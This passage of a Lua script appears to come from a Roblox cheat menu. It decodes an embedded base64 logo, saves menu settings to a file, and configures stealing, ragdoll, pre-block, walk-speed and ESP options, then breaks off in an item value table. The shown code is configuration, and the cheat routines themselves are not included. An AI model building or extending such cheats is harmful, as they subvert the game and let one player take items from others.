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"
		pcall(function()
			local v7 = getcustomasset or getsynasset
			if type(v7) ~= "function" then
				return
			elseif type(writefile) ~= "function" then
				return
			end
			local v8, list3 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/", {}
			for i = 1, 64, 1 do
				list3[string.byte(v8, i)] = i - 1
			end
			local list4, v9, v10 = {}, 0, 0
			for i2 = 1, #v6, 1 do
				v8 = list3[string.byte(v6, i2)]
				if v8 then
					v9 = (v9 * 64) + v8
					v10 += 6
					if v10 >= 8 then
						v10 -= 8
						i2 = 2 ^ v10
						list4[#list4 + 1] = string.char(math.floor(v9 / i2) % 256)
						v9 = v9 % i2
					else
					end
				else
				end
			end
			writefile("aurora_logo_christmas.png", table.concat(list4))
			list3 = v7("aurora_logo_christmas.png")
			if type(list3) == "string" then
				if list3 ~= "" then
					v5 = list3
				end
			end
		end)
	end
	local tbl, tbl2 = {
		Busy = false,
		Picked = nil,
		Rows = {},
		Visible = {},
		Binding = nil,
		ResetRank = function()
		end,
		LastResult = "Ready",
		Open = true,
	}, {
		Theme = "Halloween",
		ThemeSeason = "",
		SortByValue = true,
		SkipTrash = true,
		TrashPrice = 5,
		TrashIncome = 30,
		StealMode = "Normal",
		RagdollTech = false,
		PreBlock = false,
		PreBlockAt = 0.9,
		PreBlockPct = 69,
		WalkSpeed = 80,
		FlashKey = "G",
		MenuKey = "RightShift",
		Width = 640,
		Height = 440,
		Transparency = 0,
		Scale = 100,
		Floating = {},
		TargetESP = true,
	}
	ui.state = tbl
	ui.config = tbl2
	local clone, tbl3, list5, list6, list7 = table.clone(ui.config), {Search = "", Owner = "", Mutation = ""}, {}, {}, {}
	ui.filters = tbl3
	ui.configHooks = list6
	ui.configList = list7
	local function v11(arg)
		local tbl4 = {
			"",
			"K",
			"M",
			"B",
			"T",
			"Qa",
		}
		local v12 = 1
		while (arg >= 1000) and (v12 < #tbl4) do
			arg, v12 = arg / 1000, v12 + 1
		end
		return string.format("%.1f", arg):gsub("%.0$", "") .. (tbl4[v12] .. "/s")
	end
	local v13 = function()
		if type(writefile) == "function" then
			pcall(function()
				writefile(ui.configFile, ui.HttpService:JSONEncode(ui.config))
			end)
		end
	end
	ui.saveConfig = v13
	wait = function()
		if type(readfile) ~= "function" or type(isfile) ~= "function" then
			return nil
		end
		local ok, result = pcall(function()
			return if isfile(ui.configFile) then ui.HttpService:JSONDecode(readfile(ui.configFile)) else nil
		end)
		return if ok and type(result) == "table" then result else nil
	end
	ui.setConfig = function(arg2, arg3, arg4)
		local v14 = ui.config
		v14[arg2] = arg3
		if list5[arg2] then
			list5[arg2](arg3)
		end
		v14 = ui.configHooks
		for key, item in v14[arg2] or {} do
			pcall(item, arg3)
		end
		if not (arg4) then
			v14 = ui.saveConfig
			v14()
		end
	end
	local v15 = function(key, callback)
		local hooks = ui.configHooks[key] or {}
		ui.configHooks[key] = hooks
		hooks[#hooks + 1] = callback
	end
	ui.onConfig = v15
	local v16 = function(interval, callback)
		local entry = {Alive = true}
		ui.configList[#ui.configList + 1] = entry
		task.spawn(S.PreBlockLoop, entry, interval, callback)
		return entry
	end
	local function v17()
		local character = LocalPlayer.Character
		return character, character and character.PrimaryPart, character and (character:FindFirstChildWhichIsA("Humanoid"))
	end
	local v18 = wait()
	if v18 then
		for key2, item2 in v18 do
			if ui.config[key2] ~= nil then
				if type(item2) == type(ui.config[key2]) then
					ui.config[key2] = item2
				end
			end
		end
	end
	wait = "halloween2026"
	if ui.config.ThemeSeason ~= wait then
		ui.config.Theme = "Halloween"
		ui.config.ThemeSeason = wait
		ui.saveConfig()
	end
	list5.StealMode = function(value)
		S.Settings.Mode = value
	end
	list5.RagdollTech = function(value)
		S.Settings.RagdollTech = value == true
	end
	do
		local v19 = 1.3
		ui.grabDuration = v19
		ui.setBlockAt = function(arg5, arg6)
			S.Settings.BlockAt = arg6
			arg6 = ui.configHooks
			local list8 = arg6[arg5] or {}
			for key3, item3 in list8 do
				pcall(item3, ui.config[arg5])
			end
		end
		list5.PreBlockAt = function(value)
			local seconds = math.clamp(tonumber(value) or 0.9, 0, ui.grabDuration)
			ui.config.PreBlockPct = math.round(seconds / ui.grabDuration * 100)
			ui.setBlockAt("PreBlockPct", seconds)
		end
		list5.PreBlockPct = function(value)
			local seconds = math.clamp(tonumber(value) or 69, 0, 100) / 100 * ui.grabDuration
			ui.config.PreBlockAt = math.round(seconds * 100) / 100
			ui.setBlockAt("PreBlockAt", seconds)
		end
	end
	list5.WalkSpeed = function(value)
		S.Settings.Speed = math.clamp(tonumber(value) or 80, 20, 200)
	end
	wait = {"StealMode", "RagdollTech", "PreBlockAt", "WalkSpeed"}
	for key4, item4 in wait do
		list5[item4](ui.config[item4])
	end
	local tbl5, tbl6 = {
		["Headless Horseman"] = 5000,
		Polaroidini = 728,
		["Strawberry Elephant"] = 624.98,
		["Signore Carapace"] = 499,
		Meowl = 249.99,
		["John Pork"] = 230,
		["Skibidi Toilet"] = 198.99,
		["Los Dragons"] = 180,
		["Dragon Gingerini"] = 160,
		["Elefanto Frigo"] = 150,
		Griffin = 129.99,
		["Dragon Aquanini"] = 125,
		Arcadragon = 122.99,
		["Love Love Bear"] = 96,
		Orchidox = 81,
		Antonio = 72.99,
		["Digi Narwhal"] = 50.5,
		["Fishino Clownino"] = 39,
		Kraken = 37.99,
		["Moby Bros"] = 35.99,
		["Ginger Gerat"] = 35,
		["La Supreme Combinasion"] = 33,
		["Hydra Bunny"] = 27.19,
		["Tirilikalika Tirilikalako"] = 24.99,
		["Jelly Moby"] = 21.5,
		["Hydra Dragon Cannelloni"] = 20,
		["Pancake and Syrup"] = 20,
		["Sammyni Cakini"] = 19.99,
		["Bunny and Eggy"] = 17.99,
		Grabatron = 16,
		["Hydra Serpent"] = 14.98,
		["Los Secret Combinasionas"] = 14.94,
		["Ketupat Bros"] = 13.98,
		Venuspino = 11.99,
		["Dragon Cannelloni"] = 10.94,
		Bumbatron = 9.99,
		["Duggy Bros"] = 9.88,
		["La Casa Boo"] = 9.4,
		["Rico Dinero"] = 9,
		["Gym Bros"] = 8.9,
		["Rosey and Teddy"] = 8.88,
		["Gold and Diamond"] = 8.4,
		["Foxini Lanternini"] = 7.5,
		["Dug dug dug"] = 7.1,
		["Celularcini Viciosini"] = 7,
		Rubrikiko = 6.99,
		["Fortunu and Cashuru"] = 6.88,
		["La Breakfast Combinasion"] = 6.5,
		["Capitano Americano"] = 6.49,
		["Rubiko and Kubiko"] = 6,
		["Los Sekolahs"] = 5.99,
		["La Craft Machine"] = 5.99,
		["Los Hackers"] = 5.49,
		["Los Admins"] = 5,
		["Noo my Candy"] = 4.99,
		["Examen Bros"] = 4.7,
		["Sammyni Fattini"] = 4.46,
		["Extinct Matteo"] = 4.38,
		["La Vacca Jacko Linterino"] = 4.19,
		["Vulturino Skeletono"] = 4,
		["Sammyni Truckini"] = 4,
		["Spooky and Pumpky"] = 3.99,
		["Reinito Sleighito"] = 3.99,
		Telemorte = 3.99,
		["Los Amigos"] = 3.98,
		["Quackini Snackini"] = 3.79,
		["Guest 666"] = 3.59,
		["La Fuse Machine"] = 3.28,
		Frankentteo = 3,
		["S'more Serat"] = 3,
		["Cooki and Milki"] = 2.99,
		["Fragrama and Chocrama"] = 2.99,
		["La Food Combinasion"] = 2.99,
		["Candini Fluffini"] = 2.96,
		["Hopilikalika Hopilikalako"] = 2.96,
		["Pot Pumpkin"] = 2.93,
		["Bearito Cabinito"] = 2.9,
		["Jolly Jolly Sahur"] = 2.88,
		Tralaledon = 2.5,
		["Bunito Bunito Spinito"] = 2.49,
		["Boppin Bunny"] = 2.49,
		["Pop Pop Petalini"] = 2.49,
		["Globa Steppa"] = 2.3,
		["Nooo My Hotspot"] = 2.29,
		["Chillin Chili"] = 2.2,
		["Futbolini Skatini"] = 2.1,
		["Money Money Bros"] = 2,
		Flancito = 2,
		["Yess my examine"] = 2,
		Yetimatic = 2,
		["Popcuru and Fizzuru"] = 2,
